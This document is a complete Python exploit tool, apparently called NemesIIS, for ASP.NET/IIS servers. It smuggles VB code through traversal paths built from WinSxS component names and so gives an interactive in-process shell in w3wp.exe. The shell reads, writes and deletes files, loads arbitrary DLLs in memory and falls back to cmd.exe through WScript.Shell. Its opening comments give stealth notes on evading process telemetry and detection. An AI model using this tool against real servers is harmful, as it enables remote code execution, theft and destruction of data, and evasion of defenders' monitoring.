#!/usr/bin/env python3

# OPERATIONAL / STEALTH NOTES
#
# - whoami, pwd, ls, cat, read-b64, write-b64, rm, and clr run as CLR code in
#   the exploited ASP.NET worker (w3wp.exe). They do not call WScript.Shell,
#   Process.Start, cmd.exe, PowerShell, or another subprocess.
# - Each prompt creates a randomized VB static-constructor payload and sends one
#   fresh stock-page exploit request. Results use the HTTP response body; input
#   header names are randomized instead of using X-Cmd or X-Nemesiis.
# - Ordinary read-only built-ins drop no custom executable, script, or web shell.
#   write-b64 intentionally creates/overwrites its named file; rm removes one.
# - clr sends a small managed DLL in a randomized request header, loads it with
#   Assembly.Load(byte[]) inside w3wp.exe, creates E, and invokes E.R(). The DLL
#   is not written to target disk by this loader, but remains in the app-pool
#   AppDomain until that pool recycles.
# - When the component/depth are omitted, discovery tries the embedded WinSxS
#   corpus and 8/12/16 depths with randomized in-process result-header markers.
#   Those probes still create conspicuous traversal/compiler requests. Pin both
#   arguments after learning them to make later sessions zero-preflight.
# - Prefixing an input with ! is the sole explicit non-stealth escape: it uses
#   the original WScript.Shell + cmd.exe channel and has normal child-process
#   telemetry. There is never an automatic fallback to it.
# - This is lower-process-visibility, not artifact-free. IIS/proxy request logs,
#   vbc.exe and Temporary ASP.NET Files activity, loaded dynamic assemblies, and
#   the file/network effects requested by the operator remain detectable.
# - Built-ins need no payload cleanup. Recycle the app pool to clear loaded CLR
#   assemblies; clear compilation caches only when restoring a disposable lab.
#
"""Standalone stock-page NemesIIS in-process interactive channel.

Pin the WinSxS component and multidot depth for zero-preflight operation, or
omit either value to discover it through an embedded component corpus and
randomized in-process response-header probes.  After selection, each operator
command is carried by one independent exploit request.  Built-in verbs execute
inside w3wp.exe.  Prefixing a command with ! explicitly selects the noisier
cmd.exe fallback.

The memory loader expects a managed DLL containing a public, parameterless
class named E with a public parameterless instance method R.  R's return value
is written to the HTTP response body.  The DLL can read any configuration it
needs through System.Web.HttpContext.Current.Request.Headers.
"""

import argparse
import base64
import html
import random
import re
import socket
import ssl
import string
import sys
import urllib.parse
from pathlib import Path


SMART = "\u201d"
LS = "\u2028"
MAX_STOCK_COMPONENT = 250
MAX_HEADER_VALUE = 8192
DEFAULT_MULTIDOTS = (8, 12, 16)
KNOWN_COMPONENTS = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
)


class Response:
    def __init__(self, raw):
        self.raw = raw
        head, _, self.body = raw.partition(b"\r\n\r\n")
        lines = head.split(b"\r\n")
        try:
            self.status = int(lines[0].split()[1])
        except Exception:
            self.status = 0
        self.headers = {}
        for line in lines[1:]:
            key, sep, value = line.partition(b":")
            if sep:
                self.headers[key.decode("latin1").lower()] = value.strip().decode("latin1")
        if "chunked" in self.headers.get("transfer-encoding", "").lower():
            self.body = decode_chunked(self.body)

    def text(self):
        return self.body.decode("utf-8", "replace")


def decode_chunked(body):
    out = bytearray()
    while body:
        line, sep, body = body.partition(b"\r\n")
        if not sep:
            break
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            break
        if size == 0 or len(body) < size + 2:
            break
        out.extend(body[:size])
        body = body[size + 2:]
    return bytes(out)


def raw_request(parsed, target, headers, timeout):
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    sock = socket.create_connection((parsed.hostname, port), timeout=timeout)
    sock.settimeout(timeout)
    if parsed.scheme == "https":
        sock = ssl._create_unverified_context().wrap_socket(
            sock, server_hostname=parsed.hostname)
    host = parsed.hostname if parsed.port is None else f"{parsed.hostname}:{parsed.port}"
    lines = [f"GET {target} HTTP/1.1", f"Host: {host}", "Connection: close"]
    for name, value in headers.items():
        if not re.fullmatch(r"[A-Za-z][A-Za-z0-9-]{0,62}", name):
            raise ValueError("invalid HTTP header name")
        if any(char in value for char in "\r\n"):
            raise ValueError("header value cannot contain CR or LF")
        if len(value.encode("latin1")) > MAX_HEADER_VALUE:
            raise ValueError(
                f"header value is too large ({len(value)} bytes; limit {MAX_HEADER_VALUE})")
        lines.append(f"{name}: {value}")
    wire = ("\r\n".join(lines) + "\r\n\r\n").encode("latin1")
    sock.sendall(wire)
    out = bytearray()
    try:
        while True:
            chunk = sock.recv(65536)
            if not chunk:
                break
            out.extend(chunk)
    except socket.timeout:
        pass
    finally:
        sock.close()
    return Response(bytes(out)), wire


def vb_string(value):
    unsafe = set('\"\\/%#?:*<>|') | {SMART, "\u201c", "\u201e", "\uff02", "\r", "\n"}
    pieces, plain = [], []

    def flush():
        if plain:
            pieces.append(SMART + "".join(plain) + SMART)
            plain.clear()

    for char in value:
        if char in unsafe or ord(char) < 32 or ord(char) > 126:
            flush()
            if char == "\n":
                pieces.extend(("Chr(13)", "Chr(10)"))
            else:
                pieces.append(f"Chr({ord(char)})")
        else:
            plain.append(char)
    flush()
    return "&".join(pieces) if pieces else SMART + SMART


def stock_payload(lines):
    suffix = "".join(random.choice(string.ascii_uppercase) for _ in range(5))
    return (
        ":" + SMART + ",1)" + LS + "#If P=0" + LS + "End Sub" + LS
        + "Shared Sub New" + LS + LS.join(lines) + LS + "End Sub" + LS
        + f"Sub R{suffix}(__ctrl)" + LS + "#Const P=1" + LS + "#EndIf" + LS + "'"
    )


def stock_carrier_path(component, winsxs_component, multidots):
    if not re.fullmatch(r"[A-Za-z0-9_.-]{1,180}", winsxs_component):
        raise ValueError("invalid WinSxS component")
    if len(component) > MAX_STOCK_COMPONENT:
        raise ValueError(
            f"generated VB payload is {len(component)} characters; stock limit is "
            f"{MAX_STOCK_COMPONENT}")
    if not 3 <= multidots <= 40:
        raise ValueError("multidot count must be between 3 and 40")
    quoted = urllib.parse.quote(component, safe=",()':")
    triples = "/".join(["..."] * multidots)
    parent_count = multidots + 6
    promoted = "\\.." * parent_count
    return (
        f"/(X(A))/{quoted}/{triples}/Windows/WinSxS/{winsxs_component}/default.aspx/"
        + ("s" * (parent_count * 3)) + "/..?" + promoted + "?x"
    )


def random_header(exclude=()):
    excluded = set(exclude)
    while True:
        name = "".join(random.choice(string.ascii_letters) for _ in range(6))
        if name.lower() not in {value.lower() for value in excluded}:
            return name


def header_expr(name):
    return "c.Request.Headers(" + vb_string(name) + ")"


def discover_profile(parsed, components, multidot_counts, timeout, print_request):
    print(f"[*] deriving profile with at most {len(components) * len(multidot_counts)} "
          "randomized in-process probes")
    for multidots in multidot_counts:
        for component_name in components:
            result_name = random_header()
            nonce = "".join(random.choice(string.ascii_uppercase + string.digits)
                            for _ in range(10))
            lines = [
                "Dim c=HttpContext.Current",
                "c.Response.Headers(" + vb_string(result_name) + ")="
                + vb_string(nonce) + ":c.Response.End",
            ]
            payload = stock_payload(lines)
            path = stock_carrier_path(payload, component_name, multidots)
            if print_request:
                print("GET " + path + " HTTP/1.1")
            try:
                response, _ = raw_request(parsed, path, {}, timeout)
            except OSError as error:
                raise RuntimeError(f"profile discovery connection failed: {error}") from error
            if response.headers.get(result_name.lower()) == nonce:
                print(f"[+] derived component={component_name}; multidots={multidots}")
                return component_name, multidots
    raise RuntimeError(
        "profile discovery found no executing carrier; pin a newer component with "
        "--winsxs-component if the embedded servicing corpus is stale")


def operation(verb, argument):
    """Return (VB lines, randomized request headers, display label)."""
    if verb == "whoami":
        return [
            "Dim c=HttpContext.Current",
            "c.Response.Write(System.Security.Principal.WindowsIdentity.GetCurrent().Name):c.Response.End",
        ], {}, "whoami"

    if verb == "pwd":
        return [
            "Dim c=HttpContext.Current",
            "c.Response.Write(Environment.CurrentDirectory):c.Response.End",
        ], {}, "pwd"

    if verb == "ls":
        name = random_header()
        path = argument or "."
        return [
            "Dim c=HttpContext.Current",
            "c.Response.Write(String.Join(vbLf,IO.Directory.GetFileSystemEntries("
            + header_expr(name) + "))):c.Response.End",
        ], {name: path}, "ls"

    if verb == "cat":
        require(argument, "cat <remote-path>")
        name = random_header()
        return [
            "Dim c=HttpContext.Current",
            "c.Response.Write(IO.File.ReadAllText(" + header_expr(name) + ")):c.Response.End",
        ], {name: argument}, "cat"

    if verb == "read-b64":
        require(argument, "read-b64 <remote-path>")
        name = random_header()
        return [
            "Dim c=HttpContext.Current",
            "c.Response.Write(Convert.ToBase64String(IO.File.ReadAllBytes("
            + header_expr(name) + "))):c.Response.End",
        ], {name: argument}, "read-b64"

    if verb == "write-b64":
        path, encoded = split_write(argument)
        path_name = random_header()
        data_name = random_header((path_name,))
        base64.b64decode(encoded, validate=True)
        return [
            "Dim c=HttpContext.Current",
            "IO.File.WriteAllBytes(" + header_expr(path_name)
            + ",Convert.FromBase64String(" + header_expr(data_name) + ")):c.Response.End",
        ], {path_name: path, data_name: encoded}, "write-b64"

    if verb == "rm":
        require(argument, "rm <remote-path>")
        name = random_header()
        return [
            "Dim c=HttpContext.Current",
            "IO.File.Delete(" + header_expr(name) + "):c.Response.End",
        ], {name: argument}, "rm"

    if verb == "clr":
        require(argument, "clr <local-managed-dll>")
        raw = Path(unquote(argument)).read_bytes()
        if raw[:2] != b"MZ":
            raise ValueError("CLR payload does not begin with an MZ header")
        encoded = base64.b64encode(raw).decode("ascii")
        name = random_header()
        return [
            "Dim c=HttpContext.Current,a=Reflection.Assembly.Load(Convert.FromBase64String("
            + header_expr(name) + "))",
            "c.Response.Write(a.CreateInstance(" + vb_string("E") + ").R):c.Response.End",
        ], {name: encoded}, "clr"

    if verb == "!":
        require(argument, "!<legacy shell command>")
        name = random_header()
        return [
            "Dim c=HttpContext.Current",
            "Dim o=CreateObject(" + vb_string("WScript.Shell") + ").Exec("
            + header_expr(name) + ")",
            "c.Response.Write(o.StdOut.ReadAll()):c.Response.End",
        ], {name: "cmd /d /c (" + argument + ") 2>&1"}, "legacy-cmd"

    raise ValueError(f"unsupported operation {verb!r}; enter help for the available verbs")


def require(value, usage):
    if not value:
        raise ValueError("usage: " + usage)


def unquote(value):
    value = value.strip()
    if len(value) >= 2 and value[0] == value[-1] and value[0] in "\"'":
        return value[1:-1]
    return value


def split_write(argument):
    require(argument, "write-b64 <remote-path> :: <base64>")
    path, separator, encoded = argument.rpartition(" :: ")
    if not separator or not path or not encoded:
        raise ValueError("usage: write-b64 <remote-path> :: <base64>")
    return unquote(path), encoded.strip()


def parse_line(line):
    if line.startswith("!"):
        return "!", line[1:].strip()
    verb, _, argument = line.partition(" ")
    return verb.lower(), unquote(argument)


def body_error(response):
    body = html.unescape(response.text())
    for pattern in (
        r"Compiler Error Message:\s*</b>\s*([^<]{0,260})",
        r"Parser Error Message:\s*</b>\s*([^<]{0,260})",
        r"Exception Details:\s*</b>\s*([^<]{0,260})",
    ):
        match = re.search(pattern, body, re.I)
        if match:
            return re.sub(r"\s+", " ", match.group(1)).strip()
    return ""


def send_operation(parsed, component_name, multidots, verb, argument, timeout, print_request):
    lines, headers, label = operation(verb, argument)
    payload = stock_payload(lines)
    path = stock_carrier_path(payload, component_name, multidots)
    if print_request:
        print("GET " + path + " HTTP/1.1")
        for name, value in headers.items():
            print(f"{name}: <{len(value)} bytes>")
    response, _ = raw_request(parsed, path, headers, timeout)
    if response.status != 200:
        detail = body_error(response)
        raise RuntimeError(
            f"{label} returned HTTP {response.status}"
            + (f" ({detail})" if detail else "")
        )
    output = response.text()
    if output:
        print(output, end="" if output.endswith("\n") else "\n")
    elif label == "write-b64":
        print("[+] write-b64 completed")


def validate_templates(component_name, multidots):
    samples = (
        ("whoami", ""),
        ("pwd", ""),
        ("ls", "."),
        ("cat", "C:\\x"),
        ("read-b64", "C:\\x"),
        ("write-b64", "C:\\x :: QQ=="),
        ("rm", "C:\\x"),
        ("!", "whoami"),
    )
    for verb, argument in samples:
        lines, _, _ = operation(verb, argument)
        payload = stock_payload(lines)
        stock_carrier_path(payload, component_name, multidots)
        print(f"{verb:10} payload={len(payload)}/{MAX_STOCK_COMPONENT}")
    # The CLR template is independent of the payload's byte length.
    name = random_header()
    lines = [
        "Dim c=HttpContext.Current,a=Reflection.Assembly.Load(Convert.FromBase64String("
        + header_expr(name) + "))",
        "c.Response.Write(a.CreateInstance(" + vb_string("E") + ").R):c.Response.End",
    ]
    payload = stock_payload(lines)
    stock_carrier_path(payload, component_name, multidots)
    print(f"{'clr':10} payload={len(payload)}/{MAX_STOCK_COMPONENT}")


def shell(parsed, component_name, multidots, timeout, print_request):
    print("[+] standalone in-process NemesIIS channel ready (no profile probing)")
    print("[+] verbs: whoami, pwd, ls, cat, read-b64, write-b64, rm, clr, help, exit")
    print("[!] prefix ! explicitly uses the detectable cmd.exe fallback")
    while True:
        try:
            line = input("IIS-CLR> ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return 0
        if not line:
            continue
        if line.lower() in {"exit", "quit"}:
            return 0
        if line.lower() == "help":
            print("whoami | pwd | ls [remote-path] | cat <remote-path>")
            print("read-b64 <remote-path> | write-b64 <remote-path> :: <base64>")
            print("rm <remote-path> | clr <local-managed-dll> | !<legacy shell command> | exit")
            continue
        try:
            verb, argument = parse_line(line)
            send_operation(parsed, component_name, multidots, verb, argument,
                           timeout, print_request)
        except Exception as error:
            print(f"[-] {type(error).__name__}: {error}")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("target", help="website origin, e.g. http://10.211.55.13")
    parser.add_argument("--interactive", action="store_true", required=True,
                        help="start the only supported mode")
    parser.add_argument("--winsxs-component",
                        help="pin an aspnet_webadmin component; omit to derive from embedded corpus")
    parser.add_argument("--multidots", type=int,
                        help="pin physical-root profile; omit to derive from 8, 12, and 16")
    parser.add_argument("--timeout", type=float, default=10.0)
    parser.add_argument("--print-request", action="store_true",
                        help="print the carrier and randomized header names, but not values")
    parser.add_argument("--dry-run", action="store_true",
                        help="validate every built-in payload without making a request")
    args = parser.parse_args()

    parsed = urllib.parse.urlsplit(args.target)
    if parsed.scheme not in {"http", "https"} or not parsed.hostname:
        parser.error("target must be an http(s) website origin")
    if (parsed.path or "/").strip("/"):
        parser.error("stock mode targets the website origin, not a page URL")

    if args.dry_run:
        validate_templates(args.winsxs_component or KNOWN_COMPONENTS[0],
                           args.multidots or DEFAULT_MULTIDOTS[0])
        return 0
    if args.winsxs_component is not None and args.multidots is not None:
        component_name, multidots = args.winsxs_component, args.multidots
        # Validate pinned values before opening the interactive loop.
        stock_carrier_path(stock_payload(["Dim x=1"]), component_name, multidots)
        print(f"[+] pinned component={component_name}; multidots={multidots}; no preflight")
    else:
        components = (args.winsxs_component,) if args.winsxs_component else KNOWN_COMPONENTS
        multidot_counts = (args.multidots,) if args.multidots else DEFAULT_MULTIDOTS
        try:
            component_name, multidots = discover_profile(
                parsed, components, multidot_counts, args.timeout, args.print_request)
        except (ValueError, RuntimeError) as error:
            parser.error(str(error))
    return shell(parsed, component_name, multidots,
                 args.timeout, args.print_request)


if __name__ == "__main__":
    sys.exit(main())
